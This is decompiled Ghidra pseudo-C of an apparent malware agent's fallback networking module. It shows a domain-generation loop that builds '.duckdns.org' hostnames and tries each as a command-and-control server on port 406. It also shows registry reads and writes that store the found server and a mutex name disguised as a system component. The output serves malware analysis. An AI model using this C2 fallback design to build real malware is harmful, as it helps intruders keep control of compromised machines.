/*
 * agent/net/fallback_dga.c
 * Ghidra 12.2 pseudo-C (NOT compilable). Module/file names are reconstructed, not original.
 * functions: 13   range: 0x140088a20 - 0x14009af20
 *
 * decrypted strings in this module:
 *   0x14009af20  "Global\RuntimeBrokerAds"
 */

/* ---- fallback_init_registry @ 0x140088a20 ---- */
void fallback_init_registry(void)

{
  DAT_1400ab108 = str_1400a2060() /* "Software\Microsoft\EventSystem" */;
  DAT_1400ab110 = str_1400a20b0() /* "System" */;
  return;
}

/* ---- fallback_init_domain @ 0x140088a50 ---- */
void fallback_init_domain(void)

{
  DAT_1400ab118 = str_1400a2100() /* ".duckdns.org" */;
  if (DAT_1400ab0f8 == 0) {
    DAT_1400ab0f8 = str_1400a2150() /* "406" */;
  }
  return;
}

/* ---- c2_try_connect @ 0x140088a90 ---- */
/* WARNING: Removing unreachable block (ram,0x000140088c7b) */
/* WARNING: Removing unreachable block (ram,0x000140088c8e) */
/* WARNING: Removing unreachable block (ram,0x000140088c90) */

int c2_try_connect(LPCWSTR param_1,longlong param_2,undefined4 param_3)

{
  int iVar1;
  longlong lVar2;
  int local_490;
  int local_48c;
  longlong local_488;
  int local_478;
  int local_474;
  longlong local_470;
  undefined4 local_464;
  int local_460;
  undefined4 local_45c;
  LPCWSTR local_458;
  longlong local_450;
  undefined4 local_448;
  undefined4 local_444;
  undefined1 local_440 [4];
  undefined4 local_43c;
  undefined4 local_438;
  undefined4 local_410 [2];
  longlong lStack_408;
  CHAR local_208 [520];
  
  if ((param_1 == (LPCWSTR)0x0) || (param_2 == 0)) {
    local_490 = 0;
  }
  else if (DAT_1400c3878 == (code *)0x0) {
    local_490 = 0;
  }
  else {
    local_45c = param_3;
    local_458 = param_1;
    local_450 = param_2;
    iVar1 = WideCharToMultiByte(0xfde9,0,param_1,-1,local_208,0x200,(LPCSTR)0x0,(LPBOOL)0x0);
    if (iVar1 < 1) {
      local_490 = 0;
    }
    else {
      FUN_140040280(local_440,0,0x30);
      local_43c = 0;
      local_438 = 1;
      local_470 = 0;
      iVar1 = (*DAT_1400c3878)(local_208,local_450,local_440,&local_470);
      if ((iVar1 == 0) && (local_470 != 0)) {
        local_48c = 0;
        for (local_488 = local_470; local_488 != 0; local_488 = *(longlong *)(local_488 + 0x28)) {
          lVar2 = (*DAT_1400c3850)(*(undefined4 *)(local_488 + 4),*(undefined4 *)(local_488 + 8),
                                   *(undefined4 *)(local_488 + 0xc));
          if (lVar2 != -1) {
            FUN_1400a21a0(lVar2);
            local_460 = (*DAT_1400c3858)(lVar2,*(undefined8 *)(local_488 + 0x20),
                                         *(undefined8 *)(local_488 + 0x10));
            if (local_460 == -1) {
              local_474 = (*DAT_1400c38a0)();
              if ((local_474 == 0x2733) || (local_474 == 0x2734)) {
                local_410[0] = 1;
                local_448 = local_45c;
                local_444 = 0;
                lStack_408 = lVar2;
                if ((DAT_1400c3890 != (code *)0x0) &&
                   (iVar1 = (*DAT_1400c3890)(0,0,local_410,0,&local_448), 0 < iVar1)) {
                  local_478 = 0;
                  local_464 = 4;
                  iVar1 = (*DAT_1400c38a8)(lVar2,0xffff,0x1007,&local_478,&local_464);
                  if ((iVar1 == 0) && (local_478 == 0)) {
                    local_48c = 1;
                  }
                }
              }
            }
            else {
              local_48c = 1;
            }
            if (DAT_1400c3888 != (code *)0x0) {
              (*DAT_1400c3888)(lVar2);
            }
            if (local_48c != 0) break;
          }
        }
        if (DAT_1400c3880 != (code *)0x0) {
          (*DAT_1400c3880)(local_470);
        }
        local_490 = local_48c;
      }
      else {
        local_490 = 0;
      }
    }
  }
  return local_490;
}

/* ---- FUN_140088df0 @ 0x140088df0 ---- */
void FUN_140088df0(LPCWSTR param_1)

{
  int cbMultiByte;
  HANDLE hHeap;
  LPSTR lpMultiByteStr;
  
  if ((param_1 != (LPCWSTR)0x0) &&
     (cbMultiByte = WideCharToMultiByte(0xfde9,0,param_1,-1,(LPSTR)0x0,0,(LPCSTR)0x0,(LPBOOL)0x0),
     0 < cbMultiByte)) {
    hHeap = GetProcessHeap();
    lpMultiByteStr = HeapAlloc(hHeap,8,(longlong)cbMultiByte);
    if (lpMultiByteStr != (LPSTR)0x0) {
      WideCharToMultiByte(0xfde9,0,param_1,-1,lpMultiByteStr,cbMultiByte,(LPCSTR)0x0,(LPBOOL)0x0);
      DAT_1400ab0f0 = lpMultiByteStr;
    }
  }
  return;
}

/* ---- FUN_140088ed0 @ 0x140088ed0 ---- */
bool FUN_140088ed0(longlong param_1,longlong param_2,LPCWSTR param_3)

{
  int iVar1;
  bool bVar2;
  undefined8 in_stack_ffffffffffffffa8;
  uint uVar3;
  int local_30;
  undefined8 local_28;
  longlong local_20;
  int local_14;
  longlong local_10;
  LPCWSTR local_8;
  
  uVar3 = (uint)((ulonglong)in_stack_ffffffffffffffa8 >> 0x20);
  if ((param_1 == 0) || (param_2 == 0)) {
    bVar2 = false;
  }
  else {
    local_20 = param_1;
    local_10 = param_2;
    local_8 = param_3;
    advapi_resolve();
    if (DAT_1400ab270 == (code *)0x0) {
      bVar2 = false;
    }
    else {
      local_28 = 0;
      local_30 = (*DAT_1400ab270)(0xffffffff80000001,local_20,0,0,(ulonglong)uVar3 << 0x20,0x20006,0
                                  ,&local_28,0);
      if (local_30 != 0) {
        local_30 = (*DAT_1400ab288)(0xffffffff80000001,local_20,0,0x20006,&local_28);
      }
      if (local_30 == 0) {
        iVar1 = lstrlenW(local_8);
        local_14 = (iVar1 + 1) * 2;
        iVar1 = (*DAT_1400ab278)(local_28,local_10,0,1,local_8,local_14);
        if (DAT_1400ab298 != (code *)0x0) {
          (*DAT_1400ab298)(local_28);
        }
        bVar2 = iVar1 == 0;
      }
      else {
        bVar2 = false;
      }
    }
  }
  return bVar2;
}

/* ---- FUN_140089040 @ 0x140089040 ---- */
undefined4 FUN_140089040(longlong param_1,longlong param_2,longlong param_3)

{
  int iVar1;
  undefined4 local_40;
  uint local_3c;
  undefined8 local_38;
  longlong local_30;
  int local_24;
  undefined4 local_20;
  int local_1c;
  longlong local_18;
  longlong local_10;
  
  local_1c = 0x200;
  if (((param_1 == 0) || (param_2 == 0)) || (param_3 == 0)) {
    local_40 = 0;
  }
  else {
    local_30 = param_3;
    local_18 = param_1;
    local_10 = param_2;
    advapi_resolve();
    local_38 = 0;
    iVar1 = (*DAT_1400ab288)(0xffffffff80000001,local_18,0,0x20019,&local_38);
    if (iVar1 == 0) {
      local_20 = 0;
      local_3c = local_1c << 1;
      local_24 = (*DAT_1400ab280)(local_38,0,local_10,2,&local_20,local_30,&local_3c);
      if (DAT_1400ab298 != (code *)0x0) {
        (*DAT_1400ab298)(local_38);
      }
      if (local_24 == 0) {
        *(undefined2 *)(local_30 + ((ulonglong)(local_3c >> 1) - 1) * 2) = 0;
        local_40 = 1;
      }
      else {
        local_40 = 0;
      }
    }
    else {
      local_40 = 0;
    }
  }
  return local_40;
}

/* ---- FUN_140089170 @ 0x140089170 ---- */
undefined4 FUN_140089170(LPCWSTR param_1)

{
  DWORD DVar1;
  int iVar2;
  HANDLE hHeap;
  undefined4 local_14;
  
  if (param_1 == (LPCWSTR)0x0) {
    local_14 = 1;
  }
  else {
    while (DVar1 = WaitForSingleObject(DAT_1400bb7d0,0), DVar1 == 0x102) {
      iVar2 = c2_try_connect(param_1,(longlong)(param_1 + 0x600),*(undefined4 *)(param_1 + 0x608));
      if (iVar2 != 0) {
        iVar2 = 0;
        LOCK();
        if (DAT_1400bb7d8 == 0) {
          DAT_1400bb7d8 = 1;
        }
        else {
          iVar2 = DAT_1400bb7d8;
        }
        UNLOCK();
        if (iVar2 == 0) {
          FUN_140088df0(param_1);
          SetEvent(DAT_1400bb7c8);
        }
        break;
      }
      DVar1 = WaitForSingleObject(DAT_1400bb7d0,60000);
      if (DVar1 != 0x102) break;
    }
    hHeap = GetProcessHeap();
    HeapFree(hHeap,0,param_1);
    local_14 = 0;
  }
  return local_14;
}

/* ---- FUN_140089260 @ 0x140089260 ---- */
undefined4 FUN_140089260(LPVOID param_1)

{
  DWORD DVar1;
  int iVar2;
  HANDLE hHeap;
  undefined4 local_414;
  WCHAR local_408 [512];
  
  if (param_1 == (LPVOID)0x0) {
    local_414 = 1;
  }
  else {
    while (DVar1 = WaitForSingleObject(DAT_1400bb7d0,0), DVar1 == 0x102) {
      FUN_140040280((undefined1 *)local_408,0,0x400);
      iVar2 = FUN_140089040((longlong)param_1 + 0x400,(longlong)param_1 + 0x800,(longlong)local_408)
      ;
      if ((iVar2 != 0) &&
         (iVar2 = c2_try_connect(local_408,(longlong)param_1 + 0xc00,
                                *(undefined4 *)((longlong)param_1 + 0xc10)), iVar2 != 0)) {
        iVar2 = 0;
        LOCK();
        if (DAT_1400bb7d8 == 0) {
          DAT_1400bb7d8 = 1;
        }
        else {
          iVar2 = DAT_1400bb7d8;
        }
        UNLOCK();
        if (iVar2 == 0) {
          FUN_140088df0(local_408);
          SetEvent(DAT_1400bb7c8);
        }
        break;
      }
      DVar1 = WaitForSingleObject(DAT_1400bb7d0,60000);
      if (DVar1 != 0x102) break;
    }
    hHeap = GetProcessHeap();
    HeapFree(hHeap,0,param_1);
    local_414 = 0;
  }
  return local_414;
}

/* ---- fallback_dga_loop @ 0x140089390 ---- */
undefined4 fallback_dga_loop(LPWSTR param_1,int param_2)

{
  DWORD DVar1;
  int iVar2;
  int local_430;
  int local_42c;
  int local_428;
  int local_424;
  int local_420;
  int local_41c;
  WCHAR local_408 [516];
  
  local_41c = 0;
  do {
    if (1 < local_41c) {
      return 0;
    }
    for (local_420 = 0; local_420 < 2; local_420 = local_420 + 1) {
      for (local_424 = 0; local_424 < 2; local_424 = local_424 + 1) {
        for (local_428 = 0; local_428 < 2; local_428 = local_428 + 1) {
          for (local_42c = 0; local_42c < 2; local_42c = local_42c + 1) {
            for (local_430 = 0; local_430 < 2; local_430 = local_430 + 1) {
              DVar1 = WaitForSingleObject(DAT_1400bb7c8,0);
              if (DVar1 != 0x102) {
                return 0;
              }
              local_408[0] = L'\0';
              lstrcpynW(local_408,(LPCWSTR)(&PTR_DAT_1400a7e20)[local_41c],0x200);
              lstrcatW(local_408,(LPCWSTR)(&PTR_DAT_1400a7e20)[local_420]);
              lstrcatW(local_408,(LPCWSTR)(&PTR_DAT_1400a7e20)[local_424]);
              lstrcatW(local_408,(LPCWSTR)(&PTR_DAT_1400a7e20)[local_428]);
              lstrcatW(local_408,(LPCWSTR)(&PTR_DAT_1400a7e20)[local_42c]);
              lstrcatW(local_408,(LPCWSTR)(&PTR_DAT_1400a7e20)[local_430]);
              lstrcatW(local_408,DAT_1400ab118);
              iVar2 = FUN_1400a21e0(local_408);
              if (iVar2 == 0) {
                iVar2 = c2_try_connect(local_408,DAT_1400ab0f8,3);
                if (iVar2 != 0) {
                  lstrcpynW(param_1,local_408,param_2);
                  return 1;
                }
                Sleep(200);
              }
            }
          }
        }
      }
    }
    local_41c = local_41c + 1;
  } while( true );
}

/* ---- FUN_1400895d0 @ 0x1400895d0 ---- */
void FUN_1400895d0(LPCWSTR param_1)

{
  int iVar1;
  int local_c;
  
  if ((param_1 != (LPCWSTR)0x0) &&
     (((DAT_1400bb7e0 & 1) != 0 || (iVar1 = FUN_1400889c0(), iVar1 != 0)))) {
    EnterCriticalSection((LPCRITICAL_SECTION)&DAT_1400bb7e8);
    if (DAT_1400bb810 < 0x40) {
      for (local_c = 0; local_c < (int)DAT_1400bb810; local_c = local_c + 1) {
        iVar1 = lstrcmpiW((LPCWSTR)(&DAT_1400bb820 + (longlong)local_c * 0x200),param_1);
        if (iVar1 == 0) {
          LeaveCriticalSection((LPCRITICAL_SECTION)&DAT_1400bb7e8);
          return;
        }
      }
      lstrcpynW((LPWSTR)(&DAT_1400bb820 + (longlong)(int)DAT_1400bb810 * 0x200),param_1,0x100);
      LOCK();
      DAT_1400bb810 = DAT_1400bb810 + 1;
      UNLOCK();
    }
    LeaveCriticalSection((LPCRITICAL_SECTION)&DAT_1400bb7e8);
  }
  return;
}

/* ---- FUN_1400896c0 @ 0x1400896c0 ---- */
void FUN_1400896c0(void)

{
  if ((DAT_1400bb7e0 & 1) != 0) {
    DeleteCriticalSection((LPCRITICAL_SECTION)&DAT_1400bb7e8);
    DAT_1400bb7e0 = 0;
  }
  return;
}

/* ---- entry @ 0x1400896f0 ---- */
/* decompile mislukt: Exception while decompiling 1400896f0: process: timeout
 */

/* ---- str_14009af20 @ 0x14009af20 ---- */
longlong str_14009af20(void)

{
  FUN_1400a54a0(0x1400a7e30,
                *(longlong *)((longlong)ThreadLocalStoragePointer + (ulonglong)_tls_index * 8) +
                4000);
  return *(longlong *)((longlong)ThreadLocalStoragePointer + (ulonglong)_tls_index * 8) + 4000;
}

